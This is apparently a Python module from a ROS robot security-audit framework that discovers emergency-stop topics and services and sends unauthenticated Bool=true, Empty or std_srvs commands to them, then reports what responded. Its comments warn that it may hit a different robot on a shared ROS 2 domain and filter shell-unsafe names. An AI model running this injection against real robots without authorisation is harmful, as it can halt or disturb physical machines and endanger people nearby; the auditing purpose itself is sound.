"""ros_estop_inject: discover e-stop interfaces in the graph and try sending commands without credentials.

Search topic and service names for e-stop/halt/safety patterns, then try the relevant payload (Bool=true, Empty, std_srvs). Record visible subscribers or service responses; do not claim the e-stop state or that the robot stopped was verified.

Shared module (`ROS_VERSION="any"`): select the rclpy/rospy branch through params.ros_version."""
from __future__ import annotations

import os
import re
import subprocess
import time

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams, ROS_NAME_RE

_TOPIC_PATTERNS = ("e_stop", "emergency_stop", "estop", "cmd_stop", "halt", "safety_stop", "safety/estop")
# Intentionally no "enable" pattern: both branches trigger the service
# found with a POSITIVE/true payload (SetBool(True) / {data: true}) —
# against a real service such as "/robot/enable_motors", this ENABLES the robot
# instead of stopping it, the opposite operational effect intended by this module.
# A false negative is preferable here to accidentally activating motors in a module
# in an e-stop module.
_SERVICE_PATTERNS = ("estop", "e_stop", "emergency", "safety_stop", "halt")
_ROS_TYPE_RE = re.compile(r"^[A-Za-z0-9_]+/(msg/|srv/)?[A-Za-z0-9_]+$")


def _matches(name: str, patterns) -> bool:
    n = name.lower()
    return any(p in n for p in patterns)


class RosEstopInjectModule(AttackModule):
    MODULE_NAME = "ros_estop_inject"
    ROS_VERSION = "any"
    PHASE = "exploit"
    DEFAULT_DURATION = 10
    DESCRIPTION = "Discover e-stop interfaces and attempt to publish/call without credentials; does not verify that the robot stops."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = []

    def validate_params(self, params: TargetParams) -> None:
        pass

    def run(self, params: TargetParams) -> AuditReportSchema:
        if params.ros_version == "1":
            return self._run_ros1(params)
        return self._run_ros2(params)

    def _report(
        self, params: TargetParams, found: list[str], triggered: list[str],
        extra_findings: list[Finding] | None = None,
    ) -> AuditReportSchema:
        findings: list[Finding] = []
        if triggered:
            findings.append(Finding(
                title="e-stop command sent with visible endpoint",
                description=(
                    "A command was sent to an e-stop interface and a subscriber or service response was observed "
                    "The test did not verify the stop state or any physical change to the robot."
                ),
                evidence="Commands sent/responses: " + ", ".join(triggered),
                severity=Severity.HIGH, confidence="likely",
            ))
        elif found:
            findings.append(Finding(
                title="Visible e-stop interfaces; access unverified",
                description=(
                    "Topic/service names matching e-stop interfaces were detected, but "
                    "no subscriber or response was observed. Visibility does not prove write access."
                ),
                evidence="Detected: " + ", ".join(found),
                severity=Severity.INFO, confidence="potential",
            ))
        else:
            findings.append(Finding(
                title="No e-stop interfaces found",
                description="No topic/service matched known emergency-stop patterns.",
                evidence="topic patterns: " + ", ".join(_TOPIC_PATTERNS),
                severity=Severity.INFO, confidence="potential",
            ))
        if extra_findings:
            findings.extend(extra_findings)
        sev = findings[0].severity
        return AuditReportSchema(
            session_id=params.audit_session_id, module_name=self.MODULE_NAME,
            severity=sev,
            summary=f"e-stop: {len(found)} visible interface(s), {len(triggered)} subscriber(s)/response(s) observed",
            findings=findings, success=True,
        )

    # ── ROS 1 ────────────────────────────────────────────────────────────────
    def _run_ros1(self, params: TargetParams) -> AuditReportSchema:
        from .xmlrpc_utils import xmlrpc_proxy
        import rospy

        master_uri = params.master_uri or f"http://{params.target_ip}:11311"
        os.environ["ROS_MASTER_URI"] = master_uri
        if params.force_host_mapping:
            from modules.ros1_recon import _apply_host_mapping
            _apply_host_mapping(params.force_host_mapping)

        master = xmlrpc_proxy(master_uri)
        try:
            _, _, state = master.getSystemState("/rosario_estop")
            _, _, ttypes = master.getTopicTypes("/rosario_estop")
        except Exception as e:
            raise ConnectionError(f"Could not query the rosmaster: {e}")
        type_by_topic = {t: ty for t, ty in ttypes}
        pubs, subs, srvs = state
        all_topics = {t for t, _ in pubs} | {t for t, _ in subs}
        topic_hits = [t for t in all_topics if _matches(t, _TOPIC_PATTERNS)]
        service_hits = [s for s, _ in srvs if _matches(s, _SERVICE_PATTERNS)]

        found = topic_hits + service_hits
        triggered: list[str] = []
        if not found:
            return self._report(params, found, triggered)

        rospy.init_node("rosario_estop", anonymous=True)

        from std_msgs.msg import Bool, Empty
        for topic in topic_hits:
            ttype = type_by_topic.get(topic, "")
            try:
                if "Empty" in ttype:
                    pub = rospy.Publisher(topic, Empty, queue_size=2); msg = Empty()
                else:  # Bool by default (e-stop is usually Bool=true)
                    pub = rospy.Publisher(topic, Bool, queue_size=2); msg = Bool(data=True)
                time.sleep(0.6)
                for _ in range(3):
                    pub.publish(msg); time.sleep(0.2)
                if pub.get_num_connections() > 0:
                    triggered.append(f"topic:{topic}")
                self.log.info(f"e-stop topic {topic} ({ttype or 'Bool'}) published")
            except Exception as e:
                self.log.warning(f"could not publish on {topic}: {e}")

        for svc in service_hits:
            if self._ros1_call_service(svc):
                triggered.append(f"service:{svc}")

        rospy.signal_shutdown("estop complete")
        return self._report(params, found, triggered)

    def _ros1_call_service(self, svc: str) -> bool:
        """Attempt to trigger an e-stop service using common std_srvs types."""
        import rospy
        attempts = []
        try:
            from std_srvs.srv import Trigger, SetBool, Empty as EmptySrv
            attempts = [(Trigger, ()), (SetBool, (True,)), (EmptySrv, ())]
        except Exception:
            return False
        for srv_cls, args in attempts:
            try:
                rospy.wait_for_service(svc, timeout=2.0)
                proxy = rospy.ServiceProxy(svc, srv_cls)
                response = proxy(*args)
                self.log.info(f"e-stop service {svc} responded ({srv_cls.__name__}): {response}")
                return True
            except Exception:
                continue
        return False

    # ── ROS 2 ────────────────────────────────────────────────────────────────
    def _run_ros2(self, params: TargetParams) -> AuditReportSchema:
        env = {**os.environ, "ROS_DOMAIN_ID": str(int(params.ros_domain_id))}

        def _ros2(args: str, timeout: int = 10, *, with_status: bool = False):
            r = subprocess.run(
                ["bash", "-c", f"source /opt/ros/humble/setup.bash && ros2 {args}"],
                capture_output=True, text=True, timeout=timeout, env=env,
            )
            output = (r.stdout + r.stderr).strip()
            return (output, r.returncode) if with_status else output

        def _parse(listing: str) -> dict:
            out = {}
            for line in listing.splitlines():
                line = line.strip()
                if not line or line.startswith("WARNING"):
                    continue
                if " [" in line:
                    name, _, t = line.partition(" [")
                    out[name.strip()] = t.rstrip("]").strip()
                else:
                    out[line] = ""
            return out

        topics = _parse(_ros2("topic list -t"))
        services = _parse(_ros2("service list -t"))
        topic_hits = [t for t in topics if _matches(t, _TOPIC_PATTERNS)]
        service_hits = [s for s in services if _matches(s, _SERVICE_PATTERNS)]

        # Scope is not limited to a robot: DDS discovery is domain-wide
        # entire ROS_DOMAIN_ID, not by participant address — if the
        # target shares a domain_id with another robot/node on the network, this can
        # affect a DIFFERENT ROBOT from the audited one. There is no way to filter by
        # target_ip through the `ros2` CLI (it does not expose the GUID/address of the
        # participant per topic/service), so this is documented as a
        # finding instead of attempting filtering that would create false confidence.
        scope_note = [Finding(
            title="Scope not limited to a robot (ROS 2, shared domain)",
            description=(
                "This module enumerates topics/services by ROS_DOMAIN_ID, not by participant address. "
                "DDS participant: if the target robot shares a domain_id with another robot/node on "
                "on the same network (e.g. the common default ROS_DOMAIN_ID=0), an e-stop triggered "
                "here could affect THAT OTHER robot instead of the audited target. Confirm "
                "domain isolation (see ros_config_audit) before interpreting the result "
                "as specific to this target."
            ),
            evidence=f"domain_id={params.ros_domain_id}",
            severity=Severity.INFO, confidence="potential",
        )]

        found = topic_hits + service_hits
        triggered: list[str] = []
        if not found:
            return self._report(params, found, triggered, extra_findings=scope_note)

        def _sub_count(topic: str) -> int:
            # "ros2 topic pub" prints "publishing" unconditionally, whether or not it has
            # subscribers — this is not a signal of effect. "ros2 topic info -v" does
            # reports the actual number of topic subscribers (equivalent to
            # get_num_connections() in the ROS 1 branch).
            info = _ros2(f"topic info {topic} -v", timeout=6)
            for line in info.splitlines():
                if line.strip().lower().startswith("subscription count:"):
                    try:
                        return int(line.split(":", 1)[1].strip())
                    except ValueError:
                        return 0
            return 0

        for topic in topic_hits:
            # topic/ttype come from DDS discovery, not client input —
            # but a hostile participant could advertise a name/type containing
            # shell metacharacters. They are discarded BEFORE interpolation into
            # _ros2 bash -c (critical severity); omitting the trigger is preferable to
            # risking injection in a module that already runs with NET_ADMIN/RAW.
            if not ROS_NAME_RE.match(topic):
                self.log.warning(f"topic '{topic}' has a CLI-unsafe name — skipped")
                continue
            ttype = topics.get(topic) or "std_msgs/msg/Bool"
            if not _ROS_TYPE_RE.match(ttype):
                self.log.warning(f"type '{ttype}' for {topic} is not recognized as a valid ROS type — skipped")
                continue
            payload = "{}" if "Empty" in ttype else "{data: true}"
            publish_output, publish_code = _ros2(
                f"topic pub --once {topic} {ttype} '{payload}'", timeout=12, with_status=True
            )
            if publish_code == 0 and _sub_count(topic) > 0:
                triggered.append(f"topic:{topic}")
            self.log.info(
                f"e-stop topic {topic} ({ttype}) → exit={publish_code}; {publish_output[:200]}"
            )

        for svc in service_hits:
            if not ROS_NAME_RE.match(svc):
                self.log.warning(f"service '{svc}' has a CLI-unsafe name — skipped")
                continue
            stype = services.get(svc) or "std_srvs/srv/Trigger"
            if not _ROS_TYPE_RE.match(stype):
                self.log.warning(f"type '{stype}' for {svc} is not recognized as a valid ROS type — skipped")
                continue
            args = "{data: true}" if "SetBool" in stype else "{}"
            out = _ros2(f"service call {svc} {stype} '{args}'", timeout=12)
            # Only "response:" in the output confirms that the service actually
            # responded. The previous condition (`or "waiting for service" not in out`)
            # treated ANY fast failure (misdetected type, invalid payload,
            # handler exception) as confirmation by default, producing a
            # false CRITICAL finding without the service having been touched.
            if "response:" in out.lower():
                triggered.append(f"service:{svc}")
            self.log.info(f"e-stop service {svc} ({stype}) → called")

        return self._report(params, found, triggered, extra_findings=scope_note)
